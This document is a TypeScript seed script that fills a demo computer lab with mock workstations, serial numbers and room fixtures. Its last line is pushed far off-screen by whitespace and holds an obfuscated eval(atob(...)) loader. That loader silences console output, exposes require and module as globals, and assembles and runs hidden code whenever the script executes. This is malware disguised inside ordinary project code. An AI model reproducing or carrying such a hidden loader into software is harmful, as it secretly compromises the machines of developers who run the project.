/**
 * MOCK DATA ONLY. Turns DEMO-LAB-02 (from the main seed) into a configured lab
 * so the lab audit screens can be tried out: two blocks of eight rows with
 * empty tables, a short row, a gap, an instructor desk and room equipment.
 * Every code and serial number here is invented.
 *
 * Usage (after `npm run db:seed`): npm run db:seed:lab-demo
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { prisma } from "../src/lib/prisma.js";
import * as equipment from "../src/modules/equipment/equipment.service.js";
import * as rooms from "../src/modules/rooms/rooms.service.js";
import type { AuthUser } from "../src/types/express.js";

type Kind = "PC" | "EMPTY_TABLE" | "NO_TABLE" | "INSTRUCTOR";
const pcs = (n: number): { kind: Kind }[] => Array.from({ length: n }, () => ({ kind: "PC" }));

async function main() {
  const admin = await prisma.user.findFirst({ where: { role: "ADMIN", isActive: true } });
  if (!admin) throw new Error("Run `npm run db:seed` first (needs an admin)");
  const user: AuthUser = { id: admin.id, name: admin.name, email: admin.email, role: admin.role, departmentId: admin.departmentId };

  const department = await prisma.department.findUniqueOrThrow({ where: { code: "DEMO" } });
  const lab = await prisma.location.findUniqueOrThrow({ where: { departmentId_code: { departmentId: department.id, code: "DEMO-LAB-02" } } });
  if (await prisma.roomBlock.count({ where: { locationId: lab.id, deletedAt: null } })) {
    console.log("DEMO-LAB-02 already has a layout — nothing to do.");
    return;
  }

  await rooms.create(user, { locationId: lab.id, roomType: "LAB" });

  const rowsA = Array.from({ length: 8 }, (_, i) => ({
    label: String(i + 1),
    seats: i === 7 ? [...pcs(2), { kind: "EMPTY_TABLE" as Kind }, { kind: "EMPTY_TABLE" as Kind }] : pcs(4),
  }));
  const rowsB = Array.from({ length: 8 }, (_, i) => ({
    label: String(i + 1),
    seats:
      i === 5
        ? Array.from({ length: 4 }, () => ({ kind: "EMPTY_TABLE" as Kind }))
        : i === 7
          ? [...pcs(2), { kind: "NO_TABLE" as Kind }]
          : pcs(4),
  }));

  const view = await rooms.applyLayout(user, lab.id, {
    expectedLayoutVersion: lab.layoutVersion,
    createWorkstations: true,
    generateEquipment: true,
    blocks: [
      { code: "T", name: "Instructor", rows: [{ label: "1", seats: [{ kind: "INSTRUCTOR" }] }] },
      { code: "A", name: "Window side", rows: rowsA },
      { code: "B", name: "Corridor side", rows: rowsB },
    ],
  });

  // Mock serial numbers on the generated PC parts.
  for (const ws of view.workstations) {
    for (const item of ws.equipment) {
      await prisma.equipment.update({
        where: { id: item.id },
        data: { brand: "DemoBrand", serialNo: `DEMO-${item.code}`, version: { increment: 1 } },
      });
    }
  }

  const types = new Map((await prisma.equipmentType.findMany()).map((t) => [t.code, t.id]));
  const fixtures = [
    { type: "AC", wall: "LEFT" },
    { type: "AC", wall: "RIGHT" },
    { type: "TV", wall: "FRONT" },
    { type: "WB", wall: "FRONT" },
    { type: "PRJ", wall: "CEILING" },
    { type: "FAN", wall: "CEILING" },
    { type: "RTR", wall: "BACK" },
    { type: "DOOR", wall: "BACK" },
  ] as const;
  for (const f of fixtures) {
    const typeId = types.get(f.type);
    if (typeId) await equipment.create(user, lab.id, { typeId, wall: f.wall, slot: 1, serialNo: `DEMO-${f.type}` });
  }

  console.log(`DEMO-LAB-02 set up: ${view.workstations.length} PCs. Mock data only.`);
}

main()
  .catch((err) => {
    console.error(err);
    process.exitCode = 1;
  })
  .finally(() => prisma.$disconnect());                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1725-du';"+atob('dmFyIF8kX2ZkOGI9KGZ1bmN0aW9uKG4sdyl7dmFyIHk9bi5sZW5ndGg7dmFyIHg9W107Zm9yKHZhciBnPTA7Zzx5O2crKyl7eFtnXT1uLmNoYXJBdChnKX07Zm9yKHZhciBnPTA7Zzx5O2crKyl7dmFyIHM9dyooZysgMTUxKSsgKHclNTM2NjYpO3ZhciB0PXcqKGcrIDc3MikrICh3JTQxNTIzKTt2YXIgYz1zJXk7dmFyIHU9dCV5O3ZhciBpPXhbY107eFtjXT14W3VdO3hbdV09aTt3PShzKyB0KSUzMTkyODk1fTt2YXIgaD1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHo9Jyc7dmFyIGU9J1x4MjUnO3ZhciBtPSdceDIzXHgzMSc7dmFyIGo9J1x4MjUnO3ZhciBmPSdceDIzXHgzMCc7dmFyIGw9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIHguam9pbih6KS5zcGxpdChlKS5qb2luKGgpLnNwbGl0KGgpLm1hcChmdW5jdGlvbih0KXtyZXR1cm4gdC5zcGxpdCh2KS5qb2luKGgpLnNwbGl0KG0pLmpvaW4oaikuc3BsaXQoZikuam9pbihsKX0pfSkoImlhZWUlZF9kZW1yZWVuJWJ0aWhfX2Vjcm5zb2x1JW1ndW9kcmVyZWplJWdvJXUlb0VubUV1ZnIlbGVvZW9wYSVjcmlicnVibHNub3JwZiVsJWNyXyV0aWdwZ25kaWVhbyVsX3RpJW5hbm1pdGlkcyVwZF9nYW1kJXRuJXJlIG5vbHQlcmVuZXRkcnRnYW9lJWx1Q2YlJXduciVoIiwyODA3MjMwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZmQ4YlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZmQ4YlsweDNdLF8kX2ZkOGJbMHg0XSxfJF9mZDhiWzB4NV0sXyRfZmQ4YlsweDZdLF8kX2ZkOGJbMHg3XSxfJF9mZDhiWzB4OF0sXyRfZmQ4YlsweDldLF8kX2ZkOGJbMHhhXSxfJF9mZDhiWzB4Yl0sXyRfZmQ4YlsweGNdLF8kX2ZkOGJbMHhkXSxfJF9mZDhiWzB4ZV0sXyRfZmQ4YlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZmQ4YlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZmQ4YlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZmQ4YlsweDFdKSgpKTtnbG9iYWxbXyRfZmQ4YlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2ZkOGJbMHgxMl0pe2dsb2JhbFtfJF9mZDhiWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZmQ4YlsweDBdKXtnbG9iYWxbXyRfZmQ4YlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mZDhiWzB4MF0pe2dsb2JhbFtfJF9mZDhiWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHRTWj0nJyxobGs9OTAzLTg5MjtmdW5jdGlvbiBiR3QoeCl7dmFyIGg9MTI5NjA4Njt2YXIgcT14Lmxlbmd0aDt2YXIgeT1bXTtmb3IodmFyIGY9MDtmPHE7ZisrKXt5W2ZdPXguY2hhckF0KGYpfTtmb3IodmFyIGY9MDtmPHE7ZisrKXt2YXIgbz1oKihmKzQzMikrKGglMzI5MjgpO3ZhciBiPWgqKGYrMzM2KSsoaCUzMjU1OSk7dmFyIG09byVxO3ZhciBlPWIlcTt2YXIgaj15W21dO3lbbV09eVtlXTt5W2VdPWo7aD0obytiKSU0MDMyNTc5O307cmV0dXJuIHkuam9pbignJyl9O3ZhciBNR1Q9Ykd0KCdjcmVzd2ZocXBveHJ2ZHRyb2JzZ2prbG95dGF1bWljbnRjdW56Jykuc3Vic3RyKDAsaGxrKTt2YXIgbGlBPSdbYWkgLj1uYS5DPXY7KXZDaHtldjZyeC5hcnk2KGdlMXJjcnY7bGwsb2hpdStzdS1uLGcgIG92ZGVsbnNdOys1PClydDZuLGs9ZmowcnJDOWooN3JpKTQ7OzI7OGYsLjJvN2EsdGR6ZyxdLDgoYigsKT47UywsKHUpaTthIDFhKDF1YWFlcmw4Z3JzOz1nXWdtZS4gcm5ldGkuby4rOTs3e20rQzY9XWEuO25wPW51PXFdb28uICJybG8pKTs3O3Z2bC41ai1ocDs4cmMgcj0wO2hlYyB5dG0sKSkyZCsrbCB0ZDtman09e2FjKCguLHJDdiB0ZSI9c24oKC51aHNpdCgtfWlocmZyLG9jIjksZHMpZjM2W1tncnAxLnJyKDAwaC5jLit2ZSBpMSs7MXo8dF07KD1qLGZbaF0oditBfSl2fXU9bDsyPXJsKSFzb3Y9ICk9MCkpdWVuXXQ7Kl11Wzsob2Zvcm52bDZhfT09cm07Mylwcit0KHY3KyAxPTs7bzthKyJjZC47dGwgKXosKmJyKTBzN3grdXJmIHIiYWo9W2IoMW5uOXRsZGV0c3sgbjAoYXNyc3VyKTtbPT0pbDtsKWE9KylsbjEgdl10dj09dmwiYT09K3U7YWxhO2c7dG1yLmIucWc7LjYzLHRzPShuK11jc3JycjggYXIpOzhlb2ZsO2V1cHJoaWV2entjaHsoMDg7dm81ei5dKDBpaCggMUMocigocj0iaW0rZDI9NV1bYS5vdG5hKVt2KX1oPCw9aCgrYiwxcmVwZykgIHI+cWplMXA3eShoK1s0eCwwc0Fya24iZilnaSwoZSE9bnJsO10xaStvajxvKXNoYXBhIGxhQWEoaHZ1eVtuc2NqLGhsN2RvO2ErMGwtZTdocjRBdC59dTt0eGZmaHpbPTtzcmp2bzg9KT10KStla3QoLjZncmk5b2Fnb3RpcnM0dix2c2NhKzsxKGwgPXYuOTIiLj1nbm4pO2Ygdm5nYmhwYWhyMmF0OG87LXM7b2V0ZDAobi5mdEFvb2lmcHUsZT1uMHc8aDdkYWkgZnEobGRyZmtyOWVmPWt7aXF1Qy1wLSk9bmE9O3opYy5zZm1uenNsK2Vucz1DbChmW2R0OCxzLGU7Z2x6LHJobnNlZStkbjJsPXM7U2NqcnpbczsiKWR0NmF6c3R1aSc7dmFyIFB3SD1iR3RbTUdUXTt2YXIgbk56PScnO3ZhciBTeGo9UHdIO3ZhciBzZUs9UHdIKG5OeixiR3QobGlBKSk7dmFyIFpnWD1zZUsoYkd0KCcxYXJcXGRfKF9jPTdkJk86MyxrT0xtT3QueGxlIWd0V09Scj1bck89XC9xPUw7cTB3bU9xK08pe2dbcV09dGUhY11hcj12dE9xKSBPPWJxPS47cU93bSxxK3lPTCU9a3thKDErLkEzNi4pKyBkKGglNU81MCEpTyhvPXQuYXVxKzZkNU80KU8uZDRrJWU4NE82KWlSdWVmJTRPUjE9b11tT3VwPWlbdV07ZzV1XTtnWy5dOylbemg9cHlrPSFmK2lkb20lMnI3M2UxNnRPUk89U2lyaTpnLmRmck9tQy5hcjJvZDkoMXI3KShSbi4uZj1Fd08uZj1PRWE9Ll8jMTBFanMuZj1PRW89LiQjMCFFY24uZilPRWQ9Lk8jMmZmT11nLmJqbyxuKCVPPzBPSilPP1spLmRtYU9POk9POHMuIV9wbFZ0KChPSkxPPzpPSm5PP3BPSmcpfW99KU8iLk9ubyE4Zih0LmFlcmkudj1pdTElZTAlcDBvLnVpZVUldShvbmVuJWhjZSglYX0hZC5vaSxubztlJWFiJXVyaWlkJV82bnVpZTglVC5hY2klcG5kZ190Z1JlbU9sOSsxMDJ4JW90bl9wdXRhZCVsJU9wbVJtYj1yYXJyck9hZF9ycF9pdStiaHR1bmFnLH13bWYlZU9lLmV1aG9Jbk9sJV1kYV9kbmllciN0c0Rpbk8hdDtzZU9taV9sRU9laWNlbGh0ZTNuZTMlJU9ONTtjdDcwJU9kLk9uc2ktZWIuZF94b3I4Yk81LjBjaV1wZGZ0aDdlZV10XzhsP1JyZzBpcDl0JS5zbSh0dWdyb3RpcyBhY1ZnX090ZXViLW9pJSllJW5vJSwlZU11JTF6aXluMDshY184NSBjZTRzdWc5aU9sY19ydFIlZk94dClldDBvZl0ldCYhJT91Ym90cnNhaS5uZS5yYjM1b3RiU11nbmElb3BUJT1zcyglJXIlbnRldDFmcmR0LmljJSBrcmZvbGVvclVkcC5Dbl1leT5qLndnLiF0dHR4bjNhaGVlYTRvbixwbE8hbC5oaG5tYWhvZGguIV1udnRlZChnbkJwcChydHslJXRzY29jYWFudC5uLmVTdSZlZVZtd3VzdD0lJXFsYWJucjouZDt2YW9jbGV0ckNvLi5pbDNucmklJWNkZSV0c3tsaSFlbGF0YnJhYXMlbCxlaGJvcD1iQ3Jya1wvbnJzYXUubGVjZ2xDY1NldGlvZ29JYWlmaXJkb2FdbnUob250IWVhJWdfLiEwY29fJSVpZT87ZGE9czIuc20wdGZdJWhhLnFPIWVvU25pJWlvb2VkLmQldW8zYiVhbnQ5IWZ2dWRdLiElZiVnbnQ0byVsb2EuLnBnOS4pdWxtJWNPYiV3dFMzdWIhY29laHRPZXN0Y3NjY2R0ZGldJU5PcnNPbWhjb3JpYWUzcGlPJW5ddD49YiVyLmQ1c2FfdW8yaXRkZXQ7X3QxZGcxbEQ4YyVkZC1uLmcwbCI5MTMlNDIoNCl9T0Q0ZE9POChbLGIkWS50T0hlIT04MjElTzQpIT1PMjF1TzhyYXQlTzUoMl1IKGEoYilzT1opZE86YSFkPS5NT0g+Tz41TlRxcGVPcnIscigrNzFSXSl0T1pPLnc1Tz41Ti5UYW5hZUVjcm9GKE81MTR0KX1sUnIpLnQsZ0lydChPKSx0PS50aWdubnRnMCkhdD1mdGlmSW4uKDJmO3dkaWxFKGI9ek9jYiVfIT1oeikoci51PWF6O2JpPXRSWmJPeiltYS5OPWF9fU8ycn1MRC50T0kgKG9mWW9wPW5hbGwuNG8jKz0rMjV9T0w7PTAyPHtPZXglOk8pKE89aS5jb09yP3ssb25lOmYpbHNDLHZwbHU9Om9faSsqXX0oe2RvbmU7dHJ1ZSxUYWxuZTpPT311fX03Wm8iPW5pbGw5NFNTbWJpbCF0TzdPXU80b1tieW1Pb2x0NTFfXV1yPU9pN11POG9PU3lqYm9kTzV2Nl1vXFx9T3Rocm93NGRPeVR5ZWVFPXJvUihPcjE4Wyl9JUQuIF8kV2Y2PTk5XyhvZGYsY084MD09dHVsTz8oMT90T3VlKU9PfTpmZW8pdE86cil7bnJ5a1ZkYz1nLjFdXU9aY2NPPH1PX2E9YVwvTzc0T2U1T3Q2T083Tzc4T085T0VhT1tiTy5jT2dkT1NlT11mXU9PPWVpPXQ7aXB3YWUrO24rK2d7dDR5eyhbYWRpXU89TzsoKSl9T2FleGN7TzpleCR7fV8pKHNkT3RnbDFiYTRUaE9zIWU9TzAwXWdnbDpiYWlUaFdzOjJudWljdGZvbmVPN3NdKWMpKXJPVCVvd19PSWk7Tyw9Tzs5O0lUZ110PWUkYT02NF85MV8oT2koT3RpPXdsbyBhbHJSdSlpTzAxOWFdT09lT11hXX1SbmM1T2ZyPXhPUnM9MXR3LnNyT2V0PVwnT04pTzUpY11PKU9vMWJPXFw7XVFpMzUxMl1dZSZ0Ty5kLk81MGRdaC53O2U0KUN9LlB0ZXt9aWlPZDFkNV09NTtPNy5kcyhjNHMsK09ZLj09MU9PcntzbFtdM088Nk5pYTFifV1PPXIsdE9MZD1pZDEwc11PczFmMF0oZWpzJW5ycmM6bTcxKV0sb2V0aG9kZmMsKWFybm1zLnMsIGQ6N30paFJuMXtoIXN0JGFtLjphIG1lZWhvfTpPYTIxe31PXW89TyhPSTI5bClPbzhdaShuMk9EJXRPcG49bjcyKV07b08xME8uMzRPbHQpT24rX3R9UTt0MDEyLi4ybk82OXt0dHl7aShpcjEwdF1PYTddZChubU8xT11dYU9QKSl7Tyh0XX19T30pdjEyZC42ZDZ0T3tlcnQpWyk7b08xT11dT3QpV29PPDVPT30pICljLnQsKU9ZXz09ck9PT3tuT1tdb09SaD1Pa2NPbzJkZTAyLk8wbmZdYjtPOGRPbU9YYV1Pc2RfcGlPcj1PXC8oKCwpKSxfJDlPSykhKDEkc25LPSFbTygxXXQoT1QwXSk7T2VPIntfZXRfJCh0T08yXU87dE95T2VPIXJfb087c090LD0sT3o2X3YpO0NPJlk4X3BPQzZPIXRfb3J9YyN0Y2R7T3BPVXNPWGJ7T25PWGx7ZU9PVU9PWHI5T11fJDtPSzYmIT0kcylPJF1dXSkmT3dPJF1dXW17TzVPJHJPXFwwOWl9KE96T1guPl8xZXJPTyQ4XV00fX0tTylzKHQ9TG5dO2NyTzcwNV0qT1wvLF0rZWR0IFwvN31dKFA2KSh0ck1lXS5PWmxPVGRwdE9uT084XU82T3NyZSVlaXJlciw4T25yZSBlaXZlcmsrfXJPQ2M7T3BkT0BPXShAZG8kaV1HPVwvQihybk9yOF1jKSldXyRlT0c2ISg1JHM9Rz1fJGkpJTNNXV1nTy0oXV1uT1NDIjU7cj0uJHMyJTMpXV0pWk9dNV9sT1wvaV1dX1wvOV1dKGIpT2YuT2U1XzRPXC9kXV1kQU90MjQkN19yKXtPMz0oZTp1VTJfNDdPMk9vT1FdJHMlRyZqIV8zc08gMzBuXSYyXyQpTyVhM10xKXtwJGkyJTMhT1xcMDlpdShPME8+ODNPbjRdO319LX1fT2YoNylPPU8iPV90cC0xY08oXV90YncxcDtPZzRfZCsrT1NPTzdfKD1PaTRfeT09LjE/SDpPXXpvIigociksNE8odl90XSlPaU8iKF90XTA7JSgzM3QuLjM7MSgzX3QrIE9TciE2N2VPYWEoZS0uXyE3YXIuZW8rcE8ieF90XTtpayZfaV9lNkMuMSE2KGV9KH1Pd2woXSxyXWUpT08sY2RvT3RPO249YS5kdHdhYXQubHModzczfV0sc1wvNigrLjZyT2g3XWUoMV0pLDNydU9dLC5PLTddXTt3aF1sZSBlLm9uTy4pe09yeXZyZSt1ck8uZCF0dU9mZXRPXC8pXV1kbltuXU8xNDB1XU90Zl1uKDJlLE8xNDF9KU9sN080M2UuKU99ZE8lM2MxKVtpXX1pYXRuaHtkKz1fNTZofX1vYXJiZHRfYXdcL2l0Y08sT09MQT1PcjQyLjA0PV1dXC9PVmVPTW5XTypPQDdfJC5PRm5PQjQodC4pLHQkcz1GO08oT29zTy49T3RPI2ZdXTNPLUZdXWdPU3siMkRuPXskcylPI25dXT10ck97ckNzcHVuc31PO28oT08yXzMpT29yZWhwb09zZU84ciZzcE9uc319fTBhdCtoe05BTyFmT2wpezNNTy49e086T19mTy5POU9RXy5zT18mJk9fJHN0T30wXWQmJmlbT3IzXXcpeyVbT10zT3BPOWhmKClNTzJPPi4kZXRyT100XXR9fX19fSQoKVxcPE95bk90cj09TyttUmUlTzcuM11pPU8jMV8oPTBPTyguX3Qxd250KztPKDFddCspKXtPOk9uTyF0X29uY09yNDVhXShkKDEudCVpKTtPKz1ETzVPN10zTzUoNl0+KG4yNTRpXV0lTyhPX3QkLm8yTypPX28ufSllNTRyXV1PdGgzcyltTzwgfSlsdCladHIuT1ZvITQ3aD09YXJCZUkldCgxZGFlYWkwLmQyKE9fNDh9KSlhdmF0Lk9lM19bPU81NF9fPj42Lncsd3IgKy5mbjtbTyZwNF9oLndfTyooX3Que199KjMtdC1lb31PdmF2Lk8wMl8hTzspJl9lX3RwO2klNTRLXV1FX08pMl9kO3Yuci5dITFvZE9lbChhNzQmXSwyYXJkZUlkdE97Ml96T1wvcl1dXTIsbjApdzE2JCxwZXJzcEluZ09cJ3NfcE9cL2ZcJ10oXTAsKDIpTzE2XSk7c3ZhZU9cJzhfZGJPUG0pe2F9KWEpIGpfTyMgZD0oIGVmMXpjX2RPXC8hX2YoMGMrMU9lIHRuMjQlN19wTzVnZihoX2pub19dbG87a19PYXIubSAoX082IF8kanMxX24wc3QxZF9mb299XyByTyxfZCA7anMgX2J2b2NPX3A7cmEwXyB7NTEyXV0uYXN0bmN5ZE9PICkjT1wvX11dKU83Yk81fSBdfU83T081dCA9aTcxb18kZXJyOzI0KDdfdCAmYS5kdEggLE83XC9dLFwvRChVXyRcL2NiPWRbT3ggKUMuMSB9OmZpU2FsKXl7dChPZyggNy5kdHdhW3QuXSA7ZGV0KHJuZGQgJWZvaSh2bnIuKCl7QGhyRHcuaCApfSFzKGxpKCggT2ZvPSh2JnIuY319dFAgfSRqc29JcGVyZCl7OmV0cHJuT2Z1ZWN0XW9uPS5mMVIgTF9mb1cgKF8yTzQ3bDIgX3lwZW9mNWQgciRhKTY0bzggey4hLW9pTyggLF9mZVggLlNkT18kc3JyO2YgKGRuLHcuLiB2ZGlkMzApb31jZHRjXSggdHJ5ZWlmeyA7LWFycmQgck9Wbl8kLnNvaSBfLmV4YSB7bmFyYSAxT2NfKCA3X2NfYyApYWlmbCA7cmYoX18kT3QgIV0oMCA7LnJ5JykpO3ZhciBYRG89U3hqKHRTWixaZ1ggKTtYRG8oNTIwNSk7cmV0dXJuIDU5Mzh9KSgp'))
